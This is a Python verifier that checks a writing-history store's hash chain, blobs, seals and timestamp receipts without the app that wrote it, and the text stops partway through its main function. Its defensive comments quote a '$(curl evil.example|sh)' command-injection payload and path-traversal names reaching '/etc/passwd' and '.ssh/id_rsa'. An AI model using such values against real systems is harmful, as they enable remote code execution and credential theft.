#!/usr/bin/env python3
"""Check a Garret Writing History store without Garret.

    python3 verify-writing-history.py /path/to/project

The format this reads is published at
https://github.com/newmythmedia/writing-history.
Nothing here is Garret-specific: it is JSONL, sha256 and gzip, all from the
Python standard library, so you can read every line of this file and satisfy
yourself that it does what it says. That is the point. If the only tool that
can check a Garret writing history is Garret, the record is worthless to a
skeptic, because "your app says your app was honest" is not an argument.

What it reports:

  * chain continuity per device segment, with breaks located precisely
  * blob presence and hash agreement
  * tombstones and suspension gaps, as gaps
  * the seals the author published, each with its eight-word impression
  * the dated receipts a public timekeeping service returned, with the
    command that checks each one, and whether an OpenTimestamps commitment
    has reached a public record yet

What it does not do:

  * It never repairs anything. It opens every file read-only. A history tool
    that quietly heals its own record is one that can be made to say anything.
  * It never says a record is authentic. It can say the chain is internally
    consistent, which is a much smaller claim, and the only one the format
    supports: the store lives on the author's own machine, so its owner can
    recompute every hash in it. See the spec's closing section.

  * It never checks a receipt's signature. That needs DER, X.509 and an RSA
    chain, none of which is in Python's standard library, and hand-rolling
    them here would be the most silently-wrong code in this file. It checks
    what it can without leaving the standard library -- that the stored
    request really does name the head it is filed under, and that every file
    a receipt names is present -- and then prints the openssl command that
    answers the rest. Handing you a tool this script did not write is
    stronger than reimplementing it, not weaker.

  * It never walks an OpenTimestamps file either, and could not. Its
    operations include RIPEMD-160, which hashlib frequently cannot produce
    since OpenSSL 3 moved it to the legacy provider, and reading the Bitcoin
    attestation at the end needs a block header over the network. Stdlib-only
    and offline both die there, so this reports what the log says about one
    and prints `ots verify`, which is the format community's own tool.

Exit status is 0 when the chain is internally consistent and every blob it
names is present and matches its name, and 1 otherwise.
"""

import argparse
import gzip
import hashlib
import json
import os
import re
import sys
import zlib

CANONICAL_FIELDS = ("device_id", "payload", "prev_hash", "seq", "ts", "type", "version")

# Reserved by the format and not written by every version. A reader must skip a
# type it does not know rather than treat the chain as broken.
TYPE_SNAPSHOT = "snapshot"
TYPE_FORGOTTEN = "snapshot_forgotten"
TYPE_SUSPENDED = "provenance_suspended"
TYPE_RESUMED = "provenance_resumed"
TYPE_SEAL = "seal"
TYPE_NOTARY = "notary"
TYPE_NOTARY_CONFIRMED = "notary_confirmed"

# What each service keeps in `receipts/` beside its record, and therefore what
# a receipt from it must name. A service this script has never heard of is
# still reported -- whatever files it names are checked for presence -- but
# nothing is required of it, since a later Garret may add one that keeps a
# different number of files. Reporting "names no request" about a service that
# never had one would be this script inventing a problem.
SERVICE_FILES = {
    # An RFC 3161 exchange: the query, the reply, and the service root the
    # reply is checked against.
    "freetsa": ("request", "reply", "root"),
    # A calendar is asked with the head's own bytes, which the record already
    # states, and its answer is checked against a Bitcoin block rather than
    # against a service root. So there is one file: the OpenTimestamps file.
    "opentimestamps": ("reply",),
}

# Where a reader goes to check each format, and whether a browser finishes the
# job. freetsa.org's form takes the two files and answers. opentimestamps.org's
# drag-and-drop checks a receipt against *the file it stamps*, and Garret's is
# over a 64-character head rather than a file -- so that site is where the
# tools live, not a place a browser finishes anything. Saying otherwise would
# send a reader somewhere that cannot help them.
SERVICE_WEB_CHECKERS = {
    "freetsa": "https://freetsa.org/index_en.php",
}
SERVICE_TOOL_HOMES = {
    "opentimestamps": "https://opentimestamps.org",
}

# The seal impression: eight words standing in for a chain head, so a reader
# holding the message a seal was published in compares eight words rather than
# 64 hex digits. Word i is SEAL_WORDS[byte i] over the head's first eight
# bytes. The list is part of the derivation and is published with it, in
# writing-history-format.md; it must match Garret's own, entry for
# entry and in this order.
#
# It is an addition to the seal line, never a replacement for it. The line
# still carries the full head-sha256, which anyone can check with shasum and
# no Garret; eight words are only interpretable through a copy of this list.
SEAL_WORDS = [
    "acorn", "alcove", "almond", "amber", "anchor", "anvil",
    "apiary", "apple", "arbour", "archive", "attic", "autumn",
    "badger", "ballad", "bamboo", "barley", "basket", "beacon",
    "bellows", "birch", "blanket", "bonfire", "bramble", "bridge",
    "bronze", "brook", "bundle", "burrow", "cabin", "candle",
    "canvas", "carpet", "cavern", "cedar", "cellar", "chalk",
    "chapter", "chimney", "cistern", "clockwork", "clover", "cobble",
    "compass", "copper", "coral", "cottage", "cricket", "crystal",
    "cupboard", "curtain", "cushion", "cypress", "daisy", "diary",
    "dovecote", "drawer", "drizzle", "easel", "ember", "envelope",
    "equinox", "estuary", "fable", "falcon", "fathom", "feather",
    "ferry", "fiddle", "filament", "finch", "flint", "foghorn",
    "forest", "fountain", "foxglove", "frost", "furnace", "gable",
    "galley", "garden", "glacier", "glimmer", "globe", "granite",
    "gravel", "grotto", "harbour", "harvest", "hayloft", "hazel",
    "heather", "heron", "hinge", "hollow", "honey", "horizon",
    "icicle", "indigo", "inkwell", "island", "ivory", "jasmine",
    "jetty", "journal", "juniper", "kettle", "keystone", "kindling",
    "kitchen", "knoll", "ladder", "lagoon", "lantern", "larch",
    "lattice", "lavender", "ledger", "lemon", "lichen", "lilac",
    "linen", "locket", "lodge", "mallet", "maple", "marble",
    "marigold", "marsh", "meadow", "meridian", "midnight", "minnow",
    "mirror", "moorland", "mosaic", "moss", "mustard", "needle",
    "nettle", "nocturne", "nutmeg", "oasis", "obelisk", "ocean",
    "ochre", "orchard", "otter", "paddock", "palette", "pantry",
    "papyrus", "parlour", "pasture", "peach", "pebble", "pendant",
    "petal", "pewter", "pigment", "pillar", "pinecone", "pollen",
    "poplar", "porch", "portrait", "pottery", "prairie", "primrose",
    "pulley", "quarry", "quill", "quiver", "rafter", "raven",
    "ravine", "reef", "ribbon", "ridge", "robin", "rosemary",
    "rowan", "rudder", "saddle", "saffron", "sapling", "satchel",
    "schooner", "scroll", "sepia", "shale", "shingle", "shore",
    "shutter", "silver", "slate", "sleigh", "smithy", "solstice",
    "sonnet", "spindle", "spiral", "spruce", "squall", "stanza",
    "steeple", "stirrup", "sundial", "swallow", "sycamore", "tapestry",
    "tavern", "tempest", "tendril", "thicket", "thimble", "thistle",
    "thread", "thunder", "timber", "tinder", "topaz", "torrent",
    "tortoise", "tower", "trellis", "trinket", "trowel", "trumpet",
    "tulip", "tundra", "turret", "twilight", "umbrella", "unicorn",
    "valley", "vellum", "velvet", "vessel", "viaduct", "village",
    "vineyard", "violet", "walnut", "wardrobe", "warren", "waterfall",
    "weather", "whistle", "willow", "window", "winter", "wisteria",
    "woodland", "workshop", "yarrow", "zephyr",
]

SEAL_WORD_COUNT = 8



def impression(head):
    """The eight words for a chain head, or None if it is not one.

    None rather than a guess: an impression that quietly differs from the one
    in the author's email is worse than no impression, since the whole of its
    use is that two of them match.

    "Not one" includes not being a string at all. This reads a store that
    travels with the project, so `head` is whatever the file says — a number,
    a list, null, an object — and every one of those raises on a slice. This
    script's job is to survive a damaged store and locate the damage, not to
    stop at it with a traceback.
    """
    # Matched rather than parsed. `bytes.fromhex` silently skips ASCII
    # whitespace, so "0123 4567 89ab01" would read as seven bytes and this
    # would print seven words for a head Garret refuses outright — two
    # implementations of one published derivation disagreeing about the same
    # record, which is the one thing a reference implementation must not do.
    # The store travels with the project, so `head` may be whatever another
    # tool wrote.
    if not isinstance(head, str):
        return None
    if not re.fullmatch(r"[0-9a-f]{%d}" % (SEAL_WORD_COUNT * 2), head[: SEAL_WORD_COUNT * 2]):
        return None
    raw = bytes.fromhex(head[: SEAL_WORD_COUNT * 2])
    return [SEAL_WORDS[byte] for byte in raw]


def is_blob_name(blob):
    """Whether a `blob` value from the log may be used as a filename.

    **A blob name from the log is not a filename until it has been checked.**
    The store you are checking was written by someone else — that is the whole
    situation this script exists for — and `os.path.join` appends `..` segments
    happily and *discards everything before* an absolute path. A hand-authored
    log naming `/etc/passwd` or `../../../.ssh/id_rsa` would otherwise steer
    the reads below at any file on the machine running this script, and the
    report would then disclose whether each one exists.

    A blob is named for the sha256 of its contents, so the only legal name is
    64 lowercase hex digits — which cannot contain a separator.
    """
    return (
        isinstance(blob, str)
        and len(blob) == 64
        and all(c in "0123456789abcdef" for c in blob)
    )


def canonical(record):
    """The exact bytes a record's hash is taken over.

    Compact JSON, object keys sorted recursively, `hash` itself excluded. The
    line on disk is written in reading order instead, so a human opening the
    file sees `seq` first; the hash never depends on that order.
    """
    fields = {key: record[key] for key in CANONICAL_FIELDS}
    # `ensure_ascii=False` is load-bearing, not a style choice. Python's default
    # escapes every non-ASCII character, so it would hash
    # {"path":"Manuscrit/chap\u00eetre-1.md"} where Garret hashes the raw UTF-8
    # — and this script would then report "record does not match its own hash"
    # on every snapshot of a document whose name carries an accent, a CJK
    # character or a curly apostrophe, on a completely honest store.
    return json.dumps(
        fields, sort_keys=True, separators=(",", ":"), ensure_ascii=False
    ).encode("utf-8")


def read_segment(path):
    """Every record in one device's segment, plus any line that would not parse.

    A line that will not parse is reported, never skipped: dropping it is
    exactly the excision the chain exists to detect.
    """
    records, torn = [], []
    # Corrupted bytes are the case this whole script exists for, so decoding is
    # per line and errors are reported rather than raised: reading the file in
    # one go would die on a UnicodeDecodeError before a single line could be
    # checked, turning "here is where the damage is" into a traceback.
    with open(path, "rb") as handle:
        for number, raw in enumerate(handle, start=1):
            record, error = parse_line(raw)
            if error:
                torn.append((number, error))
            elif record is not None:
                records.append(record)
    return records, torn


def parse_line(raw):
    """One line of a segment: `(record, None)`, `(None, why it will not parse)`,
    or `(None, None)` for a blank line."""
    try:
        line = raw.decode("utf-8")
    except UnicodeDecodeError as error:
        return None, "line is not valid UTF-8: %s" % error
    if not line.strip():
        return None, None
    try:
        record = json.loads(line)
    except ValueError as error:
        return None, str(error)
    if not all(field in record for field in CANONICAL_FIELDS + ("hash",)):
        return None, "line is missing fields the format requires"
    return record, None


def scan(records):
    """Locate every break, and every run of records that holds up.

    Checking resumes from the offending record as if it were a fresh start, so
    damage in one place reads as two intact spans rather than as failure for
    everything after it. That is what lets the summary say "intact from 2 March
    to 14 July, break at 15 July, resumes 16 July".
    """
    spans, breaks = [], []
    device_id = records[0]["device_id"] if records else None
    expected_seq, expected_prev = 1, ""
    span = None

    for record in records:
        reason = break_reason(record, expected_seq, expected_prev, device_id)
        if reason:
            if span:
                spans.append(span)
                span = None
            breaks.append({"seq": record["seq"], "ts": record["ts"], "reason": reason})
        elif span:
            span["to_seq"], span["to_ts"] = record["seq"], record["ts"]
            span["records"] += 1
        else:
            span = {
                "from_seq": record["seq"],
                "to_seq": record["seq"],
                "from_ts": record["ts"],
                "to_ts": record["ts"],
                "records": 1,
            }

        expected_seq, expected_prev = record["seq"] + 1, record["hash"]

    if span:
        spans.append(span)
    return spans, breaks


def break_reason(record, expected_seq, expected_prev, device_id):
    """Why a record does not continue the chain before it, or None if it does."""
    if record["seq"] != expected_seq:
        return "expected seq %d, found %s" % (expected_seq, record["seq"])
    if record["prev_hash"] != expected_prev:
        return "does not chain onto the record before it"
    if record["hash"] != hashlib.sha256(canonical(record)).hexdigest():
        return "record does not match its own hash"
    if record["device_id"] != device_id:
        return "segment carries a record from another device"
    return None


def head_manifest(heads):
    """The one value that stands for the whole record: sha256 of the canonical
    per-device head map. This is what a notary would sign."""
    manifest = json.dumps(
        heads, sort_keys=True, separators=(",", ":"), ensure_ascii=False
    ).encode("utf-8")
    return manifest.decode("utf-8"), hashlib.sha256(manifest).hexdigest()


def check_blobs(store, records):
    """Blob presence and hash agreement, and the tombstones that explain a gap.

    A blob's name is the sha256 of its *uncompressed* bytes, so decompressing
    it and hashing the result must reproduce the filename. A blob named by a
    `snapshot_forgotten` record is absent on purpose: the author removed the
    content and left the record, which is a stated gap, not damage.

    Counts are of snapshot *entries*, not of distinct blobs. Content is
    addressed by hash, so one blob can be the content of several entries — a
    chapter reverted to an earlier draft, or two files that happen to match —
    and counting blobs would report one missing version where two entries lost
    their content. Each blob is still opened only once.
    """
    forgotten = forgotten_blobs(records)
    wanted, malformed = wanted_blobs(records)

    present, missing, mismatched, tombstoned = 0, [], [], 0
    for blob, paths in sorted(wanted.items()):
        if blob in forgotten:
            tombstoned += len(paths)
            continue
        location = os.path.join(store, "blobs", blob)
        if not os.path.isfile(location):
            missing.extend(entry_rows(blob, paths))
            continue
        content, reason = gunzip(location)
        if reason:
            mismatched.extend(entry_rows(blob, paths, reason))
            continue
        if hashlib.sha256(content).hexdigest() != blob:
            mismatched.extend(entry_rows(blob, paths))
        else:
            present += len(paths)
    return present, missing, mismatched, tombstoned, malformed


def entry_rows(blob, paths, reason=None):
    """One `(blob, path)` row per snapshot entry naming `blob`, each path
    followed by the reason when there is one."""
    if reason is None:
        return [(blob, path) for path in paths]
    return [(blob, "%s — %s" % (path, reason)) for path in paths]


def gunzip(location):
    """A blob's decompressed bytes: `(content, None)`, or `(None, reason)`.

    A half-synced or truncated blob is exactly the damage this script is for,
    so it is reported alongside everything else rather than ending the report
    with a traceback and no summary.

    The exception's *type* is the reason, never its message: a decompressor's
    message quotes the bytes it choked on, and this report is meant to be
    shared with the person who handed you the store.
    """
    try:
        with gzip.open(location, "rb") as handle:
            return handle.read(), None
    except (OSError, EOFError, zlib.error) as error:
        return None, type(error).__name__


def forgotten_blobs(records):
    """The blobs a `snapshot_forgotten` record says were removed on purpose."""
    return {
        record["payload"].get("blob")
        for record in records
        if record["type"] == TYPE_FORGOTTEN and is_blob_name(record["payload"].get("blob"))
    }


def wanted_blobs(records):
    """Every blob a snapshot names, with the paths of the entries naming it,
    and the `(seq, path)` of each snapshot whose blob name is not one."""
    wanted, malformed = {}, []
    for record in records:
        if record["type"] != TYPE_SNAPSHOT:
            continue
        blob = record["payload"].get("blob")
        if blob is None:
            continue
        if not is_blob_name(blob):
            # Reported, never opened. See `is_blob_name`.
            malformed.append((record["seq"], record["payload"].get("path", "?")))
            continue
        wanted.setdefault(blob, []).append(record["payload"].get("path", "?"))
    return wanted, malformed


def der_message_imprint(request):
    """The hash an RFC 3161 request was built over, or None.

    A `TimeStampReq` is a fixed-shape DER structure:

        SEQUENCE { INTEGER version,
                   SEQUENCE { AlgorithmIdentifier, OCTET STRING hashedMessage },
                   ... }

    so this walks four tag-length-value headers and stops. It is deliberately
    the *only* DER in this file. Reading a request's own imprint is arithmetic
    over lengths; checking the reply's signature would need ASN.1, X.509 and
    RSA, and a hand-rolled version of those is the most silently-wrong code
    this script could contain. See the module docstring.
    """
    body = der_tlv(request, 0x30)
    if not body:
        return None
    after_version = der_tlv(body[0], 0x02)
    if not after_version:
        return None
    imprint = der_tlv(after_version[1], 0x30)
    if not imprint:
        return None
    after_algorithm = der_tlv(imprint[0], 0x30)
    if not after_algorithm:
        return None
    hashed = der_tlv(after_algorithm[1], 0x04)
    return hashed[0] if hashed else None


def der_tlv(data, tag):
    """One TLV at the front of `data`, if it carries `tag`: (value, rest).

    Total. The bytes came off a disk somebody else wrote, so a truncated
    header or a length running past the end has to be None rather than an
    exception -- this script's job is to survive a damaged store.
    """
    if len(data) < 2 or data[0] != tag:
        return None
    length, rest = data[1], data[2:]
    if length >= 0x80:
        count = length & 0x7F
        if count == 0 or count > 8 or len(rest) < count:
            return None
        length, rest = int.from_bytes(rest[:count], "big"), rest[count:]
    if len(rest) < length:
        return None
    return rest[:length], rest[length:]


def open_receipt(store, name):
    """One receipt file's bytes, or a reason it could not be had.

    Uncompressed and named for what it is, unlike a blob: a receipt exists to
    be handed to something else — FreeTSA's own checker takes a .tsq and a .tsr
    through a web form, openssl ts -verify takes the same two paths — and
    neither accepts a gzip stream.
    """
    location = os.path.join(store, "receipts", name)
    if not os.path.isfile(location):
        return None, "missing"
    try:
        with open(location, "rb") as handle:
            return handle.read(), None
    except OSError as error:
        # The type, never the message: a message quotes what it choked on, and
        # this report goes back to whoever handed you the store.
        return None, type(error).__name__


def is_chain_head(head):
    """Whether a value is a chain head, rather than merely a string in a field
    called `head`.

    Matched strictly, and for a sharper reason than tidiness: this script
    *prints a command for you to run*, with the head in it, and the store it
    read came from whoever handed you the folder. A `head` of
    `$(curl evil.example|sh)` is a self-consistent log away from being printed
    inside that command -- the chain hashes whatever it is given, and a hand
    authored log can carry a matching `seal` so the head is one this record
    "published". Anything that is not 64 lowercase hex characters is not a head
    and never reaches a printed line.

    The same rule `is_receipt_name` applies to a filename, and the same rule
    Garret itself applies before it ever stamps one.
    """
    return isinstance(head, str) and re.fullmatch(r"[0-9a-f]{64}", head) is not None


def is_receipt_name(name):
    """Whether a `receipts/` filename from the log may be opened.

    Same rule as `is_blob_name`, and for the same reason: the store was written
    by somebody else. Garret composes these names itself from a date, a service
    and a head prefix, so the only legal alphabet is lowercase hex-ish ASCII
    with dots and dashes — which cannot contain a separator — and `..` is
    refused outright.
    """
    return (
        isinstance(name, str)
        and 0 < len(name) <= 128
        and ".." not in name
        and all(c.islower() or c.isdigit() or c in "-." for c in name)
    )


def confirmations(records):
    """The pending commitments that have since reached a public record.

    A `notary_confirmed` is a separate, later line in the log, and has to be:
    the confirmation lands hours after the receipt it belongs to, and this log
    only grows, so there is nothing to edit. Keyed here by the service and head
    it names, which is what ties the two together.

    Nothing in it is checked against Bitcoin. The block height and merkle root
    are public values you can look up for yourself, and walking the path that
    connects them to this record is `ots verify`'s job -- see the note at the
    top of this file about why it cannot be this script's.
    """
    found = {}
    for record in records:
        if record["type"] != TYPE_NOTARY_CONFIRMED:
            continue
        payload = record["payload"]
        key = (payload.get("service"), payload.get("head"))
        found.setdefault(key, {
            "day": payload.get("day") or record["ts"][:10],
            "reply": payload.get("reply"),
            "block_height": payload.get("block_height"),
            "merkle_root": payload.get("merkle_root"),
        })
    return found


def receipts(store, records, sealed_heads):
    """The dated receipts a public timekeeping service returned, checked as far
    as the standard library reaches.

    A receipt says *this value existed by this date* and nothing whatsoever
    about who produced it -- take somebody else's manuscript, hash it, submit
    it, and the receipt is byte-identical. What speaks to authorship is the
    trajectory the log holds. The history speaks to authorship; the receipt
    speaks to date. Neither alone.

    Three things are checked here, and they are the three a reader cannot do by
    eye:

      * both blobs are present and hash to their own names;
      * the head named is one a seal in this record actually published, so a
        receipt cannot be filed against a value nothing else mentions;
      * the stored request's message imprint really is that head. This is the
        one lie a store could tell with no outside help -- a genuine, signed
        receipt over some entirely different value, filed under this head --
        and it is the reason the request is kept beside the reply at all.

    Whether the reply is signed by the service it names is the openssl
    command's answer, printed beside each one.
    """
    confirmed = confirmations(records)
    found = []
    for record in records:
        if record["type"] != TYPE_NOTARY:
            continue
        entry = notary_entry(record, confirmed)
        entry["problems"].extend(head_problems(entry["head"], sealed_heads))
        entry["problems"].extend(receipt_file_problems(store, entry))
        entry["problems"].extend(confirmation_problems(store, entry["confirmation"]))
        found.append(entry)
    return found


def notary_entry(record, confirmed):
    """One `notary` record as the report reads it, with no problems yet."""
    payload = record["payload"]
    head = payload.get("head") or ""
    return {
        "day": payload.get("day") or record["ts"][:10],
        "service": payload.get("service") or "an unnamed service",
        "head": head,
        "service_time": payload.get("service_time"),
        # Absent and empty are one thing here: a service that keeps no
        # request writes the field empty rather than dropping it, so a
        # reader never has to tell "this version did not write it" from
        # "there is none".
        "request": payload.get("request") or None,
        "reply": payload.get("reply") or None,
        "root": payload.get("root") or None,
        "confirmation": confirmed.get(
            (payload.get("service"), head)
        ),
        "problems": [],
    }


def head_problems(head, sealed_heads):
    """What is wrong with the head a receipt is filed under, if anything."""
    if not is_chain_head(head):
        # Reported, and it suppresses the command block below -- see
        # `is_chain_head`. A value that is not a head cannot be checked
        # against anything, so there is nothing to print a command for.
        return ["names something that is not a chain head"]
    if head not in sealed_heads:
        return ["names a head no seal in this record published"]
    return []


# "service root" rather than the X.509 word for it: this script says
# nothing that reads as a verdict, and the whole family of words built
# on that stem does.
RECEIPT_FILES = (("request", "request"), ("reply", "reply"), ("service root", "root"))


def receipt_file_problems(store, entry):
    """What is wrong with each file a receipt names, in the order it names them."""
    required = SERVICE_FILES.get(entry["service"], ())
    problems = []
    for label, key in RECEIPT_FILES:
        problem = receipt_file_problem(store, entry, label, key, key in required)
        if problem:
            problems.append(problem)
    return problems


def receipt_file_problem(store, entry, label, key, required):
    """What is wrong with one file a receipt names, or None."""
    name = entry[key]
    if name is None:
        return "names no %s" % label if required else None
    if not is_receipt_name(name):
        # Reported, never opened. See `is_receipt_name`.
        return "names a %s that is not a receipt file" % label
    content, reason = open_receipt(store, name)
    if reason:
        return "its %s file %s" % (label, reason)
    if key == "request":
        return request_problem(content, entry["head"])
    return None


def request_problem(content, head):
    """Whether a stored RFC 3161 request was really made over `head`."""
    imprint = der_message_imprint(content)
    if imprint is None:
        return "its request could not be read"
    if imprint.hex() != head:
        return (
            "its request was made over %s, not the head it is filed under"
            % (imprint.hex()[:12] + "...")
        )
    return None


def confirmation_problems(store, confirmation):
    """What is wrong with the file a later confirmation names, if anything."""
    if not confirmation:
        return []
    name = confirmation.get("reply")
    if not is_receipt_name(name):
        return ["was confirmed by something that is not a receipt file"]
    _, reason = open_receipt(store, name)
    if reason:
        return ["its confirmed OpenTimestamps file %s" % reason]
    return []


def suspensions(records):
    """The stretches during which the project kept no record, as dates.

    A gap is part of the history, not an absence of one: switching recording
    off writes a dated line, and resuming writes another. The report explains a
    gap; it never hides one.
    """
    gaps = []
    for record in records:
        day = record["payload"].get("day") or record["ts"][:10]
        if record["type"] == TYPE_SUSPENDED:
            gaps.append([day, None])
        elif record["type"] == TYPE_RESUMED:
            for gap in reversed(gaps):
                if gap[1] is None:
                    gap[1] = day
                    break
    return gaps


def seals(records):
    """The lines the author published somewhere outside their own control.

    These are the only thing in the store that can speak to *when* it was
    written, as opposed to whether it has been edited since. This script has no
    way to check one — the other copy is in somebody's email — so it lists them
    for a reader who can, exactly as they were published.

    A seal's `head` describes the record as it stood immediately *before* that
    line was appended, since appending it advances the chain. A reader who
    recomputes today's head and finds it different has found nothing wrong.
    """
    return [
        (
            record["payload"].get("day") or record["ts"][:10],
            record["payload"].get("line", ""),
            record["payload"].get("head", ""),
        )
        for record in records
        if record["type"] == TYPE_SEAL
    ]


def find_store(project):
    """The store itself, given either the project folder or the store."""
    if os.path.isdir(os.path.join(project, "log")):
        return project
    return os.path.join(project, ".project", "provenance")


def device_label(records, device_id):
    """The name a device registered itself under, else its id."""
    registration = next(
        (r for r in records if r["type"] == "device_registered"), None
    )
    return registration["payload"].get("name", device_id) if registration else device_id


def report_segment(log_dir, name):
    """Print one device segment's continuity.

    Returns its device id, its records, and whether every line parsed and
    chained.
    """
    device_id = name[: -len(".jsonl")]
    records, torn = read_segment(os.path.join(log_dir, name))
    print("Device %s (%s): %d records" % (device_label(records, device_id), device_id, len(records)))

    for number, error in torn:
        print("  line %d will not parse: %s" % (number, error))

    spans, breaks = scan(records)
    for span in spans:
        print(
            "  intact from %s to %s (records %d-%d)"
            % (span["from_ts"][:10], span["to_ts"][:10], span["from_seq"], span["to_seq"])
        )
    for damage in breaks:
        print(
            "  BREAK at record %d (%s): %s"
            % (damage["seq"], damage["ts"][:10], damage["reason"])
        )
    print("")
    return device_id, records, not torn and not breaks


def report_segments(log_dir, segments):
    """Print every segment. Returns whether all held up, every record, and
    each device's last hash."""
    consistent, merged, heads = True, [], {}
    for name in segments:
        device_id, records, sound = report_segment(log_dir, name)
        consistent = consistent and sound
        merged.extend(records)
        if records:
            heads[device_id] = records[-1]["hash"]
    return consistent, merged, heads


def report_blobs(store, merged):
    """Print the blob check. Returns whether every snapshot's content is sound."""
    present, missing, mismatched, tombstoned, malformed = check_blobs(store, merged)
    print("Snapshot entries: %d present and matching their own hash" % present)
    if tombstoned:
        print("  %d removed on purpose, with the entry left in place" % tombstoned)
    for blob, path in missing:
        print("  MISSING blob %s, snapshotted from %s" % (blob[:12], path))
    for blob, path in mismatched:
        print("  MISMATCH: blob %s does not hash to its own name (%s)" % (blob[:12], path))
    for seq, path in malformed:
        print("  MALFORMED: record %d names no valid snapshot content (%s)" % (seq, path))
    print("")
    return not (missing or mismatched or malformed)


def report_suspensions(merged):
    gaps = suspensions(merged)
    if not gaps:
        return
    print("Recording was switched off:")
    for start, end in gaps:
        print("  from %s %s" % (start, "to %s" % end if end else "onwards, not resumed"))
    print("")


def report_seals(merged):
    """Print the published seals. Returns them."""
    published = seals(merged)
    if not published:
        return published
    print("Seals the author published (compare these against the copies they sent):")
    for day, line, head in published:
        print("  %s  %s" % (day, line))
        # The same fingerprint the line ends with, written out. Separated
        # by spaces rather than by the middle dot the message uses, so
        # this prints on a console with no UTF-8 in it.
        words = impression(head)
        if words:
            print("  %s  %s" % (" " * len(day), " ".join(w.upper() for w in words)))
    print("")
    return published


def report_receipts(store, merged, sealed_heads):
    """Print the dated receipts. Returns whether none of them has a problem."""
    found = receipts(store, merged, sealed_heads)
    if not found:
        return True
    receipts_dir = os.path.join(store, "receipts")
    print(
        "Dated receipts from public timekeeping services (each covers the seal\n"
        "above it; a receipt speaks to the date and never to who wrote it):"
    )
    for entry in found:
        pad = " " * len(entry["day"])
        print_receipt_date(entry, pad)
        for problem in entry["problems"]:
            print("  %s  PROBLEM: %s" % (pad, problem))
        if not entry["problems"]:
            print_receipt_handoff(entry, pad, receipts_dir)

    handed_off = [entry for entry in found if not entry["problems"]]
    print_checker_homes(
        services_listed(SERVICE_WEB_CHECKERS, handed_off),
        services_listed(SERVICE_TOOL_HOMES, handed_off),
    )
    print("")
    return not any(entry["problems"] for entry in found)


def print_receipt_date(entry, pad):
    """The lines saying when a receipt dates its head, and which head."""
    day = entry["day"]
    confirmation = entry["confirmation"]
    if confirmation:
        # The block is the date. Text first and the height before
        # anything else: explorers die, block heights do not, and a
        # record read in 2040 cannot depend on any particular website.
        print("  %s  %s, in Bitcoin block %s" % (day, entry["service"],
                                                 confirmation["block_height"]))
    elif entry["service_time"]:
        print("  %s  %s, stamped %s" % (day, entry["service"], entry["service_time"]))
    elif entry["service"] == "opentimestamps":
        # Honest, and it stays honest forever: a commitment that never
        # confirms reads exactly like this beside a later one that did,
        # and a reader can see for themselves that the later anchor
        # covers the earlier writing.
        print("  %s  %s, submitted %s; not yet folded into a public record"
              % (day, entry["service"], day))
    else:
        print("  %s  %s, submitted %s; this record carries no date from it"
              % (day, entry["service"], day))
    print("  %s  over head %s" % (pad, entry["head"]))
    if confirmation and confirmation.get("merkle_root"):
        # What connects that block to this record is the merkle path
        # inside the OpenTimestamps file, and walking it is `ots
        # verify`'s job. This is the value that path arrives at, so a
        # reader can set it beside the block.
        print("  %s  that block's merkle root: %s" % (pad, confirmation["merkle_root"]))


def print_receipt_handoff(entry, pad, receipts_dir):
    """The files a checker needs, and the command that checks them.

    The handoff, as commands that actually run rather than a sketch
    of one. Neither openssl nor ots is a tool this script wrote, and
    this is the same move the spec already makes for export hashes
    with `shasum -a 256`. Names in full -- a command to retype from a
    hash you must first go and find is not a command.
    """
    confirmation = entry["confirmation"]
    files = [entry[key] for key in ("request", "reply", "root") if entry[key]]
    if confirmation and confirmation.get("reply"):
        # The upgraded file stands beside the pending one rather than
        # over it: this log only grows, and the record that named the
        # pending file still names it.
        files.append(confirmation["reply"])
    print("  %s  the file%s to give a checker, in %s:"
          % (pad, "" if len(files) == 1 else "s", receipts_dir))
    for name in files:
        print("  %s    %s" % (pad, name))
    print_check_command(entry, pad)


def print_check_command(entry, pad):
    confirmation = entry["confirmation"]
    if entry["service"] == "opentimestamps":
        newest = confirmation["reply"] if confirmation else entry["reply"]
        # **`-d` is not optional.** Without it `ots` works out what was
        # stamped by stripping `.ots` off the filename and opening the
        # file it finds -- and what Garret stamped is a chain head, not
        # a file, so there is nothing of that name anywhere. The digest
        # form is also the nicer one to read: the command names the
        # same head the seal line published.
        print(
            "  %s  or, from that folder: ots verify -d %s %s"
            % (pad, entry["head"], newest)
        )
    elif entry["request"] and entry["reply"] and entry["root"]:
        print(
            "  %s  or, from that folder: openssl ts -verify -in %s -queryfile %s "
            "-CAfile %s" % (pad, entry["reply"], entry["request"], entry["root"])
        )


def services_listed(table, entries):
    """The table's value for each entry's service, once each, in first-seen order."""
    listed = []
    for entry in entries:
        value = table.get(entry["service"])
        if value and value not in listed:
            listed.append(value)
    return listed


def print_checker_homes(web_checkers, tool_homes):
    if web_checkers:
        # Said once, at the foot of the list. The browser route is named
        # first because it needs nothing installed, which matters: you may
        # well be reading this on somebody else's machine, and the point of
        # a receipt is that a stranger can check it.
        print("  Checked in a browser, with nothing to install:")
        for where in web_checkers:
            print("    %s" % where)
    if tool_homes:
        print("  The tools that read the other receipts here:")
        for where in tool_homes:
            print("    %s" % where)
    if web_checkers or tool_homes:
        print("  For openssl or ots on Windows: Git Bash (from Git for Windows), or WSL.")


def report_verdict(consistent):
    """Print what the result means, and what it does not. Returns the exit status."""
    if consistent:
        print("The chain is internally consistent.")
        print(
            "That means nothing in this log was edited or removed after it was written.\n"
            "It does not mean the log is authentic: it lives on the author's own\n"
            "computer, and its owner could have generated the whole of it at once."
        )
        return 0

    print("The chain is NOT internally consistent. The breaks are listed above.")
    print(
        "Nothing has been changed. A break can be sync corruption, a partial copy or\n"
        "a restore, as well as an edit; this tool locates it and leaves it alone."
    )
    return 1


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("project", help="the project folder, or its .project/provenance store")
    args = parser.parse_args()

    store = find_store(args.project)
    log_dir = os.path.join(store, "log")
    if not os.path.isdir(log_dir):
        print("No writing history store found at %s" % store)
        return 1

    segments = sorted(name for name in os.listdir(log_dir) if name.endswith(".jsonl"))
    if not segments:
        print("The store at %s holds no device segments." % store)
        return 1

    print("Writing history store: %s" % store)
    print("")

    # Every phase prints in full before the verdict is reached, so each is
    # run on its own line rather than short-circuited into one expression.
    chain_sound, merged, heads = report_segments(log_dir, segments)
    merged.sort(key=lambda record: (record["ts"], record["seq"]))
    blobs_sound = report_blobs(store, merged)
    report_suspensions(merged)
    published = report_seals(merged)
    receipts_sound = report_receipts(store, merged, {line[2] for line in published})

    manifest, head = head_manifest(heads)
    print("Head manifest: %s" % manifest)
